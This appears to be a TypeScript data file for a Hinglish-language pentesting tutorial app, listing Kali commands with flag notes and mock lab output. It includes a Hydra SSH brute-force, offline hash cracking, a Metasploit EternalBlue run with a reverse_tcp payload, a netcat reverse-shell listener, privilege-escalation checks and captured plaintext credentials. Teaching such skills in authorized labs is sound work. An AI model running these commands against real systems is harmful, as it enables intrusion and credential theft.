import { KaliCommand } from '../types';

export const KALI_COMMANDS: KaliCommand[] = [
  // Recon
  {
    id: 'nmap-sv',
    category: 'Recon',
    name: 'Nmap Service & Version Scan',
    command: 'nmap -sV -sC 10.10.99.7',
    hinglishExplanation: 'Target machine ke open ports, chal rahi services ke exact versions, aur default safe scripts ek saath check karta hai. Har pentest ka pehla solid step.',
    flags: [
      { flag: '-sV', meaning: 'Open ports par running software ka exact version detect karta hai' },
      { flag: '-sC', meaning: 'Nmap ke default safe enumeration scripts chalata hai' },
    ],
    sampleOutput: `Starting Nmap 7.95 ( https://nmap.org )
Nmap scan report for megacorp-prod (10.10.99.7)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu
80/tcp   open  http    Apache httpd 2.4.52
8080/tcp open  http    Werkzeug/2.2.2 Python/3.10`,
  },
  {
    id: 'nmap-full',
    category: 'Recon',
    name: 'Nmap Full Port SYN Scan',
    command: 'nmap -sS -p- -T4 10.10.42.15',
    hinglishExplanation: 'Saare 65,535 TCP ports ko stealth half-open SYN scan se fast check karta hai taaki koi hidden non-standard port (jaise 8443 ya 9001) miss na ho.',
    flags: [
      { flag: '-sS', meaning: 'Stealth SYN scan (3-way handshake complete nahi karta)' },
      { flag: '-p-', meaning: 'Port 1 se lekar 65535 tak sab scan karta hai' },
      { flag: '-T4', meaning: 'Aggressive fast timing template (CTF/local labs ke liye best)' },
    ],
    sampleOutput: `Scanning 10.10.42.15 [65535 ports]
Discovered open port 22/tcp on 10.10.42.15
Discovered open port 80/tcp on 10.10.42.15
Discovered open port 8443/tcp on 10.10.42.15`,
  },
  {
    id: 'gobuster-dir',
    category: 'Recon',
    name: 'Gobuster Directory Brute-Force',
    command: 'gobuster dir -u http://10.10.99.7:8080 -w /usr/share/wordlists/dirb/common.txt',
    hinglishExplanation: 'Web server ke chhupe hue folders aur admin panels (jaise /admin, /dev-console, /backup) wordlist ki help se discover karta hai.',
    flags: [
      { flag: 'dir', meaning: 'Directory/file enumeration mode select karta hai' },
      { flag: '-u', meaning: 'Target web URL specify karta hai' },
      { flag: '-w', meaning: 'Wordlist file ka path' },
    ],
    sampleOutput: `===============================================================
Gobuster v3.6 — Target: http://10.10.99.7:8080
===============================================================
/index.html           (Status: 200)
/robots.txt           (Status: 200)
/dev-console          (Status: 200) [Diagnostic Utility]
/static               (Status: 301)`,
  },
  {
    id: 'whois-dig',
    category: 'Recon',
    name: 'DNS Records Lookup',
    command: 'dig kavach.local ANY +noall +answer',
    hinglishExplanation: 'Domain ke A, MX, TXT, aur NS records nikalta hai — email servers, SPF configs aur internal IP hints dhoondhne ke kaam aata hai.',
    flags: [
      { flag: 'ANY', meaning: 'Saare available DNS record types query karta hai' },
      { flag: '+noall +answer', meaning: 'Extra clutter hata kar sirf clean answer rows dikhata hai' },
    ],
    sampleOutput: `kavach.local.   300  IN  A     10.10.50.8
kavach.local.   300  IN  MX    10 mail.kavach.local.
kavach.local.   300  IN  TXT   "v=spf1 include:_spf.kavach.local ~all"`,
  },

  // Exploitation
  {
    id: 'hydra-ssh',
    category: 'Exploitation',
    name: 'Hydra Online Password Attack',
    command: 'hydra -l arjun -P /usr/share/wordlists/rockyou.txt ssh://10.10.42.15',
    hinglishExplanation: 'Hydra ek fast online brute-force tool hai jo SSH, FTP, HTTP forms par wordlist se credentials try karta hai. Sirf authorized labs mein use karo.',
    flags: [
      { flag: '-l', meaning: 'Single username specify karta hai (-L file ke liye)' },
      { flag: '-P', meaning: 'Password wordlist file ka path' },
      { flag: 'ssh://...', meaning: 'Target protocol aur host address' },
    ],
    sampleOutput: `Hydra v9.5 starting at 2027-01-01
[DATA] attacking ssh://10.10.42.15:22/
[22][ssh] host: 10.10.42.15   login: arjun   password: password123
1 of 1 target successfully completed, 1 valid password found`,
  },
  {
    id: 'john-crack',
    category: 'Exploitation',
    name: 'John the Ripper Offline Cracker',
    command: 'john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt',
    hinglishExplanation: 'Offline leaked hashes (MD5, SHA, ZIP/SSH keys) ko bina target server ko noise bheje locally crack karta hai.',
    flags: [
      { flag: '--wordlist=', meaning: 'Dictionary attack ke liye wordlist path' },
      { flag: 'hashes.txt', meaning: 'Captured password hashes wali file' },
    ],
    sampleOutput: `Loaded 2 password hashes with no different salts (Raw-MD5)
Press 'q' or Ctrl-C to abort, almost any other key for status
Summer2026!      (backup_admin)
Session completed.`,
  },
  {
    id: 'msfconsole-start',
    category: 'Exploitation',
    name: 'Metasploit Framework Launch',
    command: 'msfconsole -q',
    hinglishExplanation: 'Metasploit duniya ka sabse popular exploitation framework hai. Iske andar search, use, set RHOSTS, set PAYLOAD aur exploit workflow follow hota hai.',
    flags: [
      { flag: '-q', meaning: 'Quiet mode — ASCII banner skip karke seedha msf6> prompt kholta hai' },
    ],
    sampleOutput: `msf6 > search eternalblue
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(...) > set RHOSTS 10.10.99.7
msf6 exploit(...) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(...) > exploit`,
  },
  {
    id: 'nc-listener',
    category: 'Exploitation',
    name: 'Netcat Reverse Shell Listener',
    command: 'nc -lvnp 4444',
    hinglishExplanation: 'Apni Kali machine par port 4444 open karke incoming reverse shell ka wait karta hai. Victim machine khud connect back karti hai, isliye inbound firewall bypass ho jaata hai.',
    flags: [
      { flag: '-l', meaning: 'Listen mode (incoming connection receive karne ke liye)' },
      { flag: '-v', meaning: 'Verbose output (connection details dikhata hai)' },
      { flag: '-n', meaning: 'DNS lookup skip karta hai (faster)' },
      { flag: '-p 4444', meaning: 'Specific local listening port number' },
    ],
    sampleOutput: `listening on [any] 4444 ...
connect to [10.10.14.3] from (UNKNOWN) [10.10.99.7] 51822
www-data@megacorp-prod:/var/www$`,
  },

  // Post-Exploitation
  {
    id: 'sudo-l',
    category: 'Post-Exploitation',
    name: 'Check Sudo Privileges',
    command: 'sudo -l',
    hinglishExplanation: 'Linux privilege escalation ka sabse pehla check! Batata hai ki current user kaunse commands root (ya NOPASSWD) privileges ke saath chala sakta hai.',
    flags: [
      { flag: '-l', meaning: 'Current user ke allowed aur forbidden sudo commands list karta hai' },
    ],
    sampleOutput: `Matching Defaults entries for www-data on megacorp-prod:
    env_reset, mail_badpass

User www-data may run the following commands on megacorp-prod:
    (ALL) NOPASSWD: /usr/bin/find`,
  },
  {
    id: 'suid-find',
    category: 'Post-Exploitation',
    name: 'Find SUID Binaries',
    command: 'find / -perm -4000 -type f 2>/dev/null',
    hinglishExplanation: 'Poore system mein aise executable files dhoondhta hai jinpar SUID bit set hai — yaani woh file owner (aksar root) ki power ke saath run hoti hai.',
    flags: [
      { flag: '-perm -4000', meaning: 'SUID permission bit wale files match karta hai' },
      { flag: '-type f', meaning: 'Sirf regular files dikhata hai' },
      { flag: '2>/dev/null', meaning: 'Permission denied error lines hide karta hai' },
    ],
    sampleOutput: `/usr/bin/passwd
/usr/bin/sudo
/usr/bin/pkexec
/usr/local/bin/backup-runner   <-- Check this custom binary!`,
  },
  {
    id: 'cron-check',
    category: 'Post-Exploitation',
    name: 'Inspect Scheduled Cron Jobs',
    command: 'cat /etc/crontab',
    hinglishExplanation: 'Dekhta hai ki kaunsi scripts root user automatically har minute/ghante chalata hai. Agar script writable hai toh instant privilege escalation possible hai.',
    flags: [
      { flag: '/etc/crontab', meaning: 'System-wide scheduled tasks configuration file' },
    ],
    sampleOutput: `# m h dom mon dow user  command
*/5 * * * *  root  /opt/scripts/cleanup.sh
0   2 * * *  root  /usr/local/sbin/rotate-logs.sh`,
  },

  // Networking
  {
    id: 'arp-table',
    category: 'Networking',
    name: 'Inspect ARP Cache (MITM Check)',
    command: 'arp -a',
    hinglishExplanation: 'Local network ke IP-to-MAC address mappings dikhata hai. Agar do alag IPs (jaise router aur koi random host) ka MAC address same dikhe, toh ARP spoofing ho rahi hai!',
    flags: [
      { flag: '-a', meaning: 'Kernel ARP table ke saare cached entries print karta hai' },
    ],
    sampleOutput: `gateway (192.168.1.1) at c4:12:f5:88:1a:01 [ether] on eth0
workstation (192.168.1.24) at 08:00:27:ab:cd:19 [ether] on eth0
rogue-host (192.168.1.45) at de:ad:be:ef:00:45 [ether] on eth0`,
  },
  {
    id: 'tcpdump-http',
    category: 'Networking',
    name: 'Live Packet Capture (tcpdump)',
    command: 'tcpdump -i eth0 port 80 -A',
    hinglishExplanation: 'Wireshark ka terminal version! Network interface eth0 par port 80 (plain HTTP) ke live packets ko ASCII text mein print karta hai.',
    flags: [
      { flag: '-i eth0', meaning: 'Network interface select karta hai' },
      { flag: 'port 80', meaning: 'Sirf HTTP traffic filter karta hai' },
      { flag: '-A', meaning: 'Packet payload ko readable ASCII format mein dikhata hai' },
    ],
    sampleOutput: `02:14:03.410884 IP 192.168.1.24.49812 > 10.10.50.8.80: Flags [P.]
POST /api/auth/login HTTP/1.1
Host: portal.kavach.local
username=arjun.ops&password=Kavach@2027!`,
  },
  {
    id: 'iptables-list',
    category: 'Networking',
    name: 'Blue Team Firewall Rules',
    command: 'iptables -L -n -v',
    hinglishExplanation: 'Linux firewall rules check karta hai — kaunse ports allowed/blocked hain aur kitne packets drop hue. Blue Team hardening aur incident response ke liye zaroori.',
    flags: [
      { flag: '-L', meaning: 'Saari active firewall chains list karta hai' },
      { flag: '-n', meaning: 'IP aur port numbers numeric format mein dikhata hai' },
      { flag: '-v', meaning: 'Packet aur byte counters ke saath verbose output' },
    ],
    sampleOutput: `Chain INPUT (policy DROP 142 packets)
num   pkts bytes target  prot opt source        destination
1     842  91K   ACCEPT  tcp  --  0.0.0.0/0     0.0.0.0/0    tcp dpt:22
2     210  18K   DROP    tcp  --  0.0.0.0/0     0.0.0.0/0    tcp dpt:445`,
  },
];
